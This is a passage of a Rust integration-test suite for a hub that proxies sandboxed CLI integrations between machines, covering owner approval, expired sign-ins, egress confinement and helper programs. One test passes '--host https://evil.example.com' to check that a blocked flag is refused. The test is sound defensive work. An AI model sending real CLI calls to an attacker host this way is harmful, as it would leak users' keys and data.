                let why = w.refused(EXEC_TOOL, json!({ "integration": "agent-browser", "args": argv, "stdin": stdin })).await;
                assert!(why.contains(said), "{name}: {argv:?} {stdin:?} at {tier}: {why}");
            }
            // The first order either machine is sent is the first of these.
            let piped = r#"[["open", "https://example.com"], ["fill", "@e1", "connect"], ["snapshot"]]"#;
            for (asked, given) in [(&["open", "https://example.com"][..], None), (&["batch", "open https://example.com", "snapshot -i"], None), (&["batch", "--bail"], Some(piped))] {
                let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": asked, "stdin": given })).await;
                let machine = if here { &mut w.laptop } else { &mut w.studio };
                let order = tokio::time::timeout(QUICK, machine.until("its machine's order", order_of)).await.expect("its machine is asked");
                assert!(matches!(&order.op, IntegrationOp::Exec { run, stdin, .. } if run.argv == words(asked) && stdin.as_deref() == given && run.proxied != here && run.remote_browser != here), "{name}: {:?}", order.op);
                let ended = IntegrationRunOutput { exit_code: Some(0), ..IntegrationRunOutput::default() };
                machine.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ended) })).await;
                assert_eq!(w.result(&call).await.error, None);
            }
        }
    }
}

/// A machine that says it holds a browser for calls from elsewhere is sent
/// one, marked as such; one that did not come up there is told what to do.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_call_from_elsewhere_drives_a_browser_where_its_machine_holds_one() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, pill_proto::integrations_exec::INTEGRATION_REMOTE_BROWSER_FEATURE];
    let mut w = World::open_with("integrations-held-browser", &features, Runs::Laptop, |hub, plugins, _studio| {
        every_bundled(plugins);
        hub.set_env("PILL_HUB_FEATURES", pill_proto::integrations_exec::REMOTE_BROWSER_PRODUCT_FEATURE);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("agent-browser", &studio, None, "standard");
    w.connect("bruno", &studio, None, "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["open", "https://example.com"] })).await;
    let order = w.studio_runs("✓ Example Domain\n").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && run.remote_browser), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);

    let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": ["open", "https://example.com"] })).await;
    let order = tokio::time::timeout(QUICK, w.studio.until("the studio's order", order_of)).await.expect("the studio is asked");
    let ended = IntegrationRunOutput { exit_code: Some(1), stderr: "✗ Auto-launch failed: Failed to launch Chrome".into(), ..IntegrationRunOutput::default() };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ended) })).await;
    let answer: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert!(answer["hint"].as_str().is_some_and(|hint| hint.contains("could not start its browser")), "{answer}");

    // One sure to open none is not marked so; a `batch` of the same is.
    for (argv, held) in [(&["skills", "get", "core"][..], false), (&["--version"], false), (&["batch", "skills get core"], true)] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "agent-browser", "args": argv })).await;
        let order = w.studio_runs_for(&call, "said\n").await;
        assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && run.remote_browser == held), "{argv:?}: {:?}", order.op);
        assert_eq!(w.result(&call).await.error, None);
    }

    // No other integration is ever marked so.
    let call = w.call(EXEC_TOOL, json!({ "integration": "bruno", "args": ["run"] })).await;
    let order = w.studio_runs("").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && !run.remote_browser), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);
}

/// Wave AMN-4: an agent reaching for a cloud through the Layer-2 tools is
/// told, whole, how to make a server there and attach it as an
/// Agent-Managed node (`agent_hints.agent_managed_node`): in its
/// suggestion and in the Settings catalog (`setup`); the catalog's note
/// marks it by its transports alone. An integration that cannot host one
/// says nothing of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_thread_is_told_how_to_make_an_agent_managed_node_through_a_cloud() {
    let mut w = World::open("integrations-agent-managed", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let written: Value = serde_json::from_str(&std::fs::read_to_string(plugins().join("integrations/aws/pill-plugin.json")).unwrap()).unwrap();
    let hint = written["agent_hints"]["agent_managed_node"].clone();
    assert_eq!(hint["supported"], true, "AWS carries agent_managed_node: {hint}");
    let steps = hint["provisioning_steps"].to_string();
    assert!(steps.contains("integration_id aws") && steps.contains("hub_ssh_public_key") && steps.contains("node:<managed_node_id>"), "{steps}");

    // Suggested for a server task, with the whole hint.
    let call = w.call("integration_suggest", json!({ "task": "launch an EC2 instance on AWS for a game server" })).await;
    let suggested: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(suggested["suggestions"][0]["id"], "aws", "{suggested}");
    assert_eq!(suggested["suggestions"][0]["agent_managed_node"], hint, "{suggested}");
    let call = w.call("integration_suggest", json!({ "task": "open a github pull request" })).await;
    let suggested: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    assert_eq!(suggested["suggestions"][0]["id"], "github", "{suggested}");
    assert!(suggested["suggestions"][0].get("agent_managed_node").is_none(), "{suggested}");

    // The catalog stays compact (Review 1 P2-1): its note marks a cloud
    // by its transports alone, by query and whole. Whole, every built-in
    // that carries a hint (AWS, Contabo, ...) is marked so, and no other.
    let marker = json!({ "transports": hint["transports"] });
    let call = w.call("integration_catalog", json!({ "query": "aws" })).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let aws = listed["integrations"].as_array().unwrap().iter().find(|i| i["id"] == "aws").cloned().unwrap_or_else(|| panic!("{listed}"));
    assert_eq!(aws["agent_managed_node"], marker, "{listed}");
    // Looked up by name, it says how to use it too; a broad listing does not.
    assert_eq!((&aws["quick_examples"], &aws["safety_notes"]), (&written["agent_hints"]["quick_examples"], &written["agent_hints"]["safety_notes"]), "{listed}");
    let call = w.call("integration_catalog", json!({})).await;
    let listed: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let marked_by_manifest = |id: &str| -> Value {
        let Ok(raw) = std::fs::read_to_string(plugins().join(format!("integrations/{id}/pill-plugin.json"))) else { return Value::Null };
        let node = serde_json::from_str::<Value>(&raw).unwrap()["agent_hints"]["agent_managed_node"].clone();
        if node.is_null() {
            return Value::Null;
        }
        let transports = if node["transports"].is_null() { json!(["ssh_tunnel", "outbound_join"]) } else { node["transports"].clone() };
        json!({ "transports": transports })
    };
    assert!(!listed.to_string().contains("provisioning_steps"), "the steps are integration_suggest's alone");
    for listed in listed["integrations"].as_array().unwrap() {
        let id = listed["id"].as_str().unwrap();
        let said = w.answered("integration_catalog", json!({ "query": id })).await;
        let item = &said["integrations"][0];
        assert_eq!(item["id"], id, "the one named comes first: {said}");
        let want = if id == "aws" { marker.clone() } else { marked_by_manifest(id) };
        assert_eq!(item.get("agent_managed_node").cloned().unwrap_or(Value::Null), want, "{item}");
        assert!(!said.to_string().contains("provisioning_steps"), "the steps are integration_suggest's alone");
    }

    // The Settings catalog a thread reads with `setup`: null where none.
    for (id, want) in [("aws", hint.clone()), ("github", Value::Null), ("docker", Value::Null), ("stripe-link", Value::Null)] {
        let setup = w.answered("integration_catalog", json!({ "setup": true, "query": id })).await;
        assert_eq!((&setup["entries"][0]["id"], &setup["entries"][0]["agent_managed_node"]), (&json!(id), &want), "{setup}");
    }
}

/// `#26009` Step 3a P2-3 / P2-6(b,c): calls at once from one thread raise
/// one ask; the owner's yes turns Other machines and sandboxes back on (the
/// hub finishing `integration.update` as the owner) and the call then runs
/// on the host; a no stands, and the thread is told so instead of asking
/// again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_owners_answer_to_a_reach_ask_is_honoured_and_asked_once() {
    let mut w = World::open("integrations-proxy-reach-ask", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let docker = w.client.created("integration.connect", json!({ "integration_id": "docker", "default_node": studio }));
    w.grant("docker", "standard");
    w.client.done("integration.update", json!({ "connection": docker, "proxy_allowed": false }));
    let part_of = |w: &mut World, ask: &str| w.client.get("row", json!({ "kind": "ask", "id": ask }))["row"]["parts"][0]["id"].as_str().unwrap().to_owned();

    // Two calls at once: one ask.
    let (first, second) = (w.call(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await, w.call(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await);
    // Both results, in whichever order they come: `until` drops a frame it does not pick.
    let mut got: std::collections::HashMap<String, ToolResult> = std::collections::HashMap::new();
    w.laptop
        .until("both calls' results", |frame| {
            if let HubFrame::ToolResult(result) = frame {
                if result.call == first || result.call == second {
                    got.insert(result.call.clone(), result.clone());
                }
            }
            (got.len() == 2).then_some(())
        })
        .await;
    let (a, b) = (&got[&first], &got[&second]);
    assert_eq!((a.error.as_deref(), b.error.as_deref()), (None, None), "{a:?} {b:?}");
    let (a, b): (Value, Value) = (serde_json::from_str(&a.content).unwrap(), serde_json::from_str(&b.content).unwrap());
    assert_eq!((a["asked"].as_bool(), b["asked"].as_bool()), (Some(true), Some(true)), "{a} {b}");
    assert_eq!(a["ask"], b["ask"], "never two asks for the same thing: {a} {b}");
    let ask = a["ask"].as_str().unwrap().to_owned();

    // The owner's yes: turned back on, and the call runs held on the host.
    let part = part_of(&mut w, &ask);
    w.client.done("ask.answer", json!({ "ask": ask, "part": part, "value": { "kind": "yes" } }));
    let mut on = false;
    for _ in 0..50 {
        let rows = w.client.get("rows", json!({ "kind": "integration_connection" }));
        if rows.to_string().contains("\"proxy_allowed\":true") {
            on = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert!(on, "the owner's yes turned it on");
    let call = w.call(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    let order = w.studio_runs("CONTAINER ID\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied, "held on its host");
    assert_eq!(w.result(&call).await.error, None);

    // Off again: asked anew; the owner's no stands, and is said.
    w.client.done("integration.update", json!({ "connection": docker, "proxy_allowed": false }));
    let asked = w.answered(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    let again = asked["ask"].as_str().unwrap().to_owned();
    assert_ne!(again, ask, "a new ask once the switch moved");
    let part = part_of(&mut w, &again);
    w.client.done("ask.answer", json!({ "ask": again, "part": part, "value": { "kind": "no" } }));
    let refused = w.answered(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    assert_eq!((refused["asked"].as_bool(), refused["refused"].as_bool(), refused["proxy_allowed"].as_bool()), (Some(false), Some(true), Some(false)), "{refused}");
    let told = w.answered("integration_request_access", json!({ "integration": "docker", "reason": "ps" })).await;
    assert_eq!(told["refused"].as_bool(), Some(true), "never asked again: {told}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent the studio");
    let _ = (&w.hub, &w.laptop_id);
}

/// A profile a thread is given whose check on its machine answered `gh`'s
/// 401 is said as such by `integration_exec` (its state, its machine and the
/// check's reason), never as access to ask the owner for, and nothing is
/// sent the machine. Reached from here, the owner's fix is all it waits on;
/// once its owner turns off Other machines and sandboxes, it says why this
/// thread could not reach it even then, and promises no "try again".
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_given_profile_signed_out_on_its_machine_is_said_as_such_never_as_access_to_ask_for() {
    let mut w = World::open("integrations-proxy-signed-out", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let github = w.client.created("integration.connect", json!({ "integration_id": "github", "default_node": studio }));
    let mut add = |name: &str, slug: &str| {
        let made = w.client.created("integration.profile_add", json!({ "integration_id": "github", "name": name, "slug": slug, "account_label": slug, "capability_tier": "admin" }));
        w.hub.signed_in(&made);
        made
    };
    // Orbix, signed in, is never this place's: Personal alone is.
    let (personal, _orbix) = (add("Personal", "personal"), add("Orbix", "orbix"));
    w.client.done("integration.set_access", json!({ "place": { "kind": "home" }, "integration_id": "github", "profiles": [{ "profile": personal, "max_capability_tier": "standard" }] }));
    // The owner's check of its sign-in: `gh` on the studio answers 401.
    let tested = {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd("integration.profile_test", json!({ "integration_id": "github", "profile_id": "personal" })))
    };
    w.studio_answers(IntegrationResult::Probed { found: true, ok: false, reason: Some("HTTP 401: Bad credentials (https://api.github.com/user)".into()) }).await;
    let _ = tested.await.unwrap();
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": personal }))["row"].clone();
    assert_eq!(row["auth_state"], "expired", "{row}");

    // Reached from here: the outage, the owner's fix, and a "try again".
    for named in [json!(null), json!("personal")] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": named, "args": ["pr", "list"] })).await;
        for part in ["github is given to this thread but cannot run now", "profile `personal`: its sign-in expired", "the studio", studio.as_str(), "401", "signs it in again in Settings, Integrations", "no access request needed", "try again once the owner has fixed it"] {
            assert!(why.contains(part), "{named}: {part:?} in {why}");
        }
        assert!(!why.contains("integration_request_access") && !why.contains("orbix"), "{named}: {why}");
    }
    let listed = w.answered("integration_catalog", json!({ "query": "github" })).await;
    let entry = listed["integrations"].as_array().unwrap().iter().find(|i| i["id"] == "github").cloned().unwrap();
    assert_eq!((&entry["connected"], &entry["usable"]), (&json!(true), &json!([])), "{entry}");
    assert_eq!((entry["unavailable"][0]["profile"].as_str(), entry["unavailable"][0]["auth_state"].as_str(), entry["unavailable"][0]["node_id"].as_str()), (Some("personal"), Some("expired"), Some(studio.as_str())), "{entry}");
    let suggested = w.answered("integration_suggest", json!({ "task": "open a github pull request" })).await;
    let next = suggested["suggestions"].as_array().unwrap().iter().find(|s| s["id"] == "github").map(|s| s["next"].to_string()).unwrap();
    assert!(next.contains("cannot run now") && !next.contains("integration_request_access"), "{next}");

    // Its owner turns off Other machines and sandboxes: why this thread
    // could not reach it even once fixed, and no "try again".
    w.client.done("integration.update", json!({ "connection": github, "proxy_allowed": false }));
    for named in [json!(null), json!("personal")] {
        let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": named, "args": ["pr", "list"] })).await;
        for part in ["profile `personal`: its sign-in expired", "even once fixed, from where this thread runs", "runs only on the machine that keeps it", "no access request needed"] {
            assert!(why.contains(part), "{named}: {part:?} in {why}");
        }
        assert!(!why.contains("try again") && !why.contains("integration_request_access"), "{named}: {why}");
    }
    let listed = w.answered("integration_catalog", json!({ "query": "github" })).await;
    let entry = listed["integrations"].as_array().unwrap().iter().find(|i| i["id"] == "github").cloned().unwrap();
    assert!(entry.get("unavailable").is_none(), "not reachable from here: never listed as merely signed out: {entry}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent the studio");

    // A profile this place was not given: the same words as one not there.
    let hidden = w.refused(EXEC_TOOL, json!({ "integration": "github", "profile": "orbix", "args": ["pr", "list"] })).await;
    assert_eq!(hidden, "github has no profile \"orbix\" this thread may use (not found, or not given to its place): `integration_catalog` lists those it may");
    let _ = (&w.laptop_id, &w.calls);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_thread_in_an_isolated_vm_is_held_as_a_caller_from_elsewhere() {
    let mut w = World::open("integrations-proxy-vm", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::VmOnLaptop).await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["repo", "view"] })).await;
    let order = w.studio_runs("pill-tech/pill\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied, "a VM is never its host machine");
    assert_eq!(w.result(&call).await.error, None);
    // Docker kept on the laptop itself, its owner's switch off: still not
    // the VM's. The laptop holds no call from elsewhere in a sandbox of its
    // own, so turning the switch back on would open nothing: said, never
    // asked (`#26009` Review 1 m2).
    let docker = w.client.created("integration.connect", json!({ "integration_id": "docker", "default_node": laptop }));
    w.grant("docker", "standard");
    w.client.done("integration.update", json!({ "connection": docker, "proxy_allowed": false }));
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await.contains("only on the machine that keeps it"));
    assert!(w.refused("integration_request_access", json!({ "integration": "docker", "reason": "ps" })).await.contains("turned off Other machines and sandboxes"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_from_before_is_never_sent_an_integration() {
    let mut w = World::open("integrations-proxy-old", &[], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await.contains("update this machine"));
}

/// A3b-2: a call from elsewhere is held in the OS's own sandbox on the
/// host, so a machine whose pill.dev is from before is told to update, and
/// one whose system cannot confine (Windows, Linux without Landlock) is
/// told so, never to update (A3b-2 Review 2 P2-1); its own threads still
/// use it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_that_cannot_hold_a_call_in_the_oss_sandbox_is_never_sent_one() {
    let mut w = World::open("integrations-proxy-unconfined", &[INTEGRATION_EXEC_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    let said = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    assert!(said.contains("update this machine"), "{said}");

    let mut w = World::open("integrations-proxy-no-confine", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    let said = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    assert!(said.contains("system cannot hold") && !said.contains("update"), "{said}");

    // `#17089`: a node that holds a call in its sandbox but says nothing of
    // its network runs a pill.dev from before egress confinement: told to
    // update, never sent the call (no silent downgrade).
    let mut w = World::open("integrations-proxy-no-egress", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    let said = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    assert!(said.contains("from before integrations' network egress confinement: update this machine's pill.dev, then retry"), "{said}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
}

/// `#62133` P2-1: a Windows machine without its administrator setup holds a
/// tool that reaches no network for threads elsewhere, and no other. It and
/// each tool are said so in the catalog, the owner is asked to turn the
/// first back on and never the second (it would open nothing), and turned
/// on, the first runs there and the second is refused in words.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_windows_machine_before_its_setup_lets_in_a_tool_that_reaches_no_network_alone() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_HELPERS_FEATURE, INTEGRATION_EGRESS_APPCONTAINER_FEATURE];
    let mut w = World::open_with("integrations-proxy-windows-offline", &features, Runs::Laptop, |hub, plugins, _| {
        with_shipped(plugins, "pandoc");
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    let catalog = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
    let caps = &catalog["node_capabilities"][&studio];
    assert_eq!((&caps["sandboxes_integrations"], &caps["sandboxes_offline_integrations"], &caps["confinement_tier"]), (&json!(false), &json!(true), &json!("appcontainer")), "{caps}");
    let offline = |id: &str| catalog["entries"].as_array().unwrap().iter().find(|e| e["id"] == id).unwrap_or_else(|| panic!("{id} listed"))["runtime"]["offline"].clone();
    assert_eq!((offline("pandoc"), offline("docker")), (json!(true), json!(false)));

    let pandoc = w.client.created("integration.connect", json!({ "integration_id": "pandoc", "default_node": studio }));
    let docker = w.client.created("integration.connect", json!({ "integration_id": "docker", "default_node": studio }));
    for (id, connection) in [("pandoc", &pandoc), ("docker", &docker)] {
        w.grant(id, "standard");
        w.client.done("integration.update", json!({ "connection": connection, "proxy_allowed": false }));
    }
    let asked = w.answered(EXEC_TOOL, json!({ "integration": "pandoc", "args": ["--version"] })).await;
    assert_eq!(asked["asked"].as_bool(), Some(true), "turned back on, it runs there: {asked}");
    let again = w.answered("integration_request_access", json!({ "integration": "pandoc", "reason": "Convert the report" })).await;
    assert_eq!((again["asked"].as_bool(), &again["ask"]), (Some(true), &asked["ask"]), "{again}");
    for (tool, args) in [(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })), ("integration_request_access", json!({ "integration": "docker", "reason": "List the containers" }))] {
        let refused = w.refused(tool, args).await;
        assert!(refused.contains("Docker runs only on the"), "{tool}: never asked for: {refused}");
    }

    for connection in [&pandoc, &docker] {
        w.client.done("integration.update", json!({ "connection": connection, "proxy_allowed": true }));
    }
    let call = w.call(EXEC_TOOL, json!({ "integration": "pandoc", "args": ["--version"] })).await;
    let order = w.studio_runs_for(&call, "pandoc 3\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && !run.reaches_network(), "held there, offline: {run:?}");
    assert_eq!(w.result(&call).await.error, None);
    let refused = w.refused(EXEC_TOOL, json!({ "integration": "docker", "args": ["ps"] })).await;
    assert!(refused.contains("one-time administrator setup"), "{refused}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
}

/// A pure-SaaS CLI that runs `node` besides its own program and is opted in
/// for other machines, written into a world's plugins folder. It has the
/// runtime PostHog's CLI had before its built-in moved to PostHog's hosted
/// server, on no vendor's own hosts.
fn with_helped_cli(plugins: &Path) {
    let manifest = json!({
        "spec": 1,
        "id": "dev.pill.helped",
        "name": "Helped",
        "version": "1.0.0",
        "kind": "integration",
        "publisher": "pill.dev",
        "built_in": true,
        "icon": "icon.svg",
        "summary": "Queries a service through its own helper",
        "setup_url": "https://us.example.com/settings/keys",
        "category": "research_data",
        "tier": "open_source_cli",
        "license": "MIT",
        "upstream_repo": "https://github.com/example/helped",
        "binary_name": "helped-cli",
        "install": { "strategy": "cargo", "version": "0.20.2", "package_spec": "helped-cli", "no_auto_update": true },
        "runtime": {
            "mode": "cli",
            "command": "helped-cli",
            "blocked_flags": [{ "flag": "--host" }],
            "exec_helpers": ["node"],
            "os_support": ["macos", "linux"],
            "execution_locality": "any_node",
            "proxy_allowed": true,
            "capability_tiers": ["read_only", "standard", "admin"]
        },
        "profiles": { "multi_profile": true, "isolation": "xdg_env", "default_profile": "default" },
        "auth": {
            "flow": "api_key_guided",
            "secrets": [{ "name": "api_key", "env": "HELPED_API_KEY", "label": "API key", "create_url": "https://us.example.com/settings/keys" }],
            "test_args": ["api", "whoami"]
        },
        "agent_hints": { "summary_line": "Queries a service.", "recommend_when": "Use to query the example service.", "capability_tags": ["example", "query"], "quick_examples": [], "safety_notes": [] },
        "permissions": { "network": ["us.example.com", "eu.example.com"] }
    });
    let to = plugins.join("integrations").join("helped");
    std::fs::create_dir_all(&to).unwrap();
    std::fs::write(to.join("pill-plugin.json"), manifest.to_string()).unwrap();
}

/// The shipped manifest of `id`, copied into a world's plugins folder.
fn with_shipped(plugins: &Path, id: &str) {
    let to = plugins.join("integrations").join(id);
    std::fs::create_dir_all(&to).unwrap();
    std::fs::copy(shipped_manifest(id), to.join("pill-plugin.json")).unwrap();
}

/// `#18273`: a CLI opted in with its helper (`runtime.exec_helpers:
/// ["node"]`): a call from elsewhere carries the helper to a machine that
/// says it runs helpers, and one from before is told to update, never sent
/// the call (its exec allowlist would refuse `node`). The catalog says
/// which tier holds each machine's calls, read alone.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_call_naming_a_helper_goes_only_to_a_machine_that_runs_helpers() {
    let old = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let mut w = World::open_with("integrations-proxy-helpers-old", &old, Runs::Laptop, |hub, plugins, _| {
        with_helped_cli(plugins);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("helped", &studio, None, "standard");
    let said = w.refused(EXEC_TOOL, json!({ "integration": "helped", "args": ["api", "tools"] })).await;
    assert!(said.contains("from before integrations' helper programs: update this machine's pill.dev, then retry"), "{said}");
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "nothing is sent it");
    // A call that names no helper still goes to it.
    w.connect("github", &studio, Some(("Work", "work")), "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    let order = w.studio_runs("ok\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.exec_helpers.is_empty() && run.proxied);
    assert_eq!(w.result(&call).await.error, None);

    let new = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_HELPERS_FEATURE, INTEGRATION_EGRESS_USER_NETNS_FEATURE];
    let mut w = World::open_with("integrations-proxy-helpers", &new, Runs::Laptop, |hub, plugins, _| {
        with_helped_cli(plugins);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("helped", &studio, None, "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "helped", "args": ["api", "tools"] })).await;
    let order = w.studio_runs("tools\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.proxied && run.program == "helped-cli");
    assert_eq!(run.exec_helpers, words(&["node"]), "its helper, for the studio to find and hold");
    assert_eq!(run.allowed_hosts, words(&["us.example.com", "eu.example.com"]));
    assert_eq!(w.result(&call).await.error, None);
    // Its blocked flags still hold before any machine is asked.
    assert!(w.refused(EXEC_TOOL, json!({ "integration": "helped", "args": ["--host", "https://evil.example.com", "api", "tools"] })).await.contains("--host"));
    let catalog = {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.catalog", "args": {} }))).await.unwrap().unwrap()
    };
    let caps = &catalog["node_capabilities"][&studio];
    assert_eq!((caps["exec_helpers"].clone(), caps["confinement_tier"].clone()), (json!(true), json!("user_netns")), "{caps}");
}

/// A CLI that names its daemon's local socket (`permissions.unix_sockets`): a
/// call from elsewhere carries it, as written, to a Mac that can let the call
/// out to it; a Mac from before is told to update, and a Linux machine that
/// its sandbox cannot. Neither is sent anything.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_call_naming_local_sockets_goes_only_to_a_mac_that_reaches_them() {
    let sockets = ["~/.helped/app.sock", "/var/run/helped/app.sock"];
    let base = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_HELPERS_FEATURE];
    for (name, more, why) in [
        ("integrations-proxy-sockets", &[INTEGRATION_EGRESS_SEATBELT_FEATURE, INTEGRATION_UNIX_SOCKETS_FEATURE][..], None),
        ("integrations-proxy-sockets-old", &[INTEGRATION_EGRESS_SEATBELT_FEATURE], Some("from before integrations' local Unix sockets: update this machine's pill.dev, then retry")),
        ("integrations-proxy-sockets-linux", &[INTEGRATION_EGRESS_USER_NETNS_FEATURE, INTEGRATION_UNIX_SOCKETS_FEATURE], Some("sandbox cannot allowlist local Unix sockets for a call held in it")),
    ] {
        let features: Vec<&str> = base.iter().chain(more).copied().collect();
        let mut w = World::open_with(name, &features, Runs::Laptop, |hub, plugins, _| {
            with_helped_cli(plugins);
            let file = plugins.join("integrations/helped/pill-plugin.json");
            let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
            manifest["permissions"]["unix_sockets"] = json!(sockets);
            std::fs::write(&file, manifest.to_string()).unwrap();
            hub.stop();
            hub.start_again();
        })
        .await;
        let studio = w.studio_id.clone();
        let row = w.client.created("integration.connect", json!({ "integration_id": "helped", "default_node": studio }));
        w.grant("helped", "standard");
        let catalog = {
            let mut client = w.hub.client();
            tokio::task::spawn_blocking(move || client.try_get("read", json!({ "name": "integration.catalog", "args": {} }))).await.unwrap().unwrap()
        };
        assert_eq!(catalog["node_capabilities"][&studio]["unix_sockets"], json!(why.is_none()), "{name}");
